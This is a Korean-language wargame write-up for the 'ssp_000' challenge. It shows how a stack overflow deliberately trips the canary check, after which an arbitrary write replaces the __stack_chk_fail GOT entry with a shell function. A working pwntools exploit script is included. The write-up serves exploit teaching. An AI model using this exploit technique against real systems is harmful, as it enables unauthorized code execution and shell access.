---
title: "ssp_000"
date: 2026-12-02
summary: "ssp_000 문제 풀이"
tags: ["Wargame"]
updated: 2026-12-02
# 이 파일은 Notion 에서 만들어졌습니다. 직접 고치면 다음 동기화에 덮입니다.
# 원본: https://app.notion.com/p/ssp_000-42a830f66e3d8017884ef882e1d10a7c
---
# Structure
![get_shell()](d542fe6980.png)
쉘을 실행하는 함수이다.
![main()](9e9917c3c4.png)
프로그램이 실행되면 0x40 크기의 버퍼를 선언하고, 해당 버퍼에 0x80 크기의 입력 값을 read() 함수로 받는다.
후에 10진수로 addr, value를 입력받아 addr 주소에 value 값을 넣는다.
![checksec](e451afd094.png)
PIE를 제외한 보호 기법들이 걸려있다.
# Vuln
buf = 0x40, 입력 길이 = 0x80으로 bof가 발생한다. <br>하지만 카나리를 우회할 수 있는 방법이 없기에 Partial RELRO 상태를 이용하여 GOT Overwrite가 가능하다.
bof가 가능해 canary fail을 일으키고, 원하는 주소에 원하는 값을 넣을 수 있기에 __stack_chk_fail() 함수의 got에 get_shell() 함수 주소를 넣으면 익스가 가능하다.
# Exploit
```python
from pwn import *

context.arch = 'amd64'

# p = process('./ssp_000')
p = remote(HOST, PORT)
e = ELF('./ssp_000')

p.sendline(b'A'*0x80)

p.sendlineafter('Addr : ', str(e.got['__stack_chk_fail']).encode())
p.sendlineafter('Value : ', str(e.symbols['get_shell']).encode())

p.interactive()
```
따라서 canary fail할 수 있는 값을 buf에 넣어준 후, 입력값이 10진수 형태로 __stack_chk_fail() 함수 got에 get_shell 주소를 넣어서 코드를 실행하면
![](f203f8a640.png)
플래그를 얻을 수 있다.
# Notes
주소 입력시에 서식 지정자에 맞게 짜야 한다.
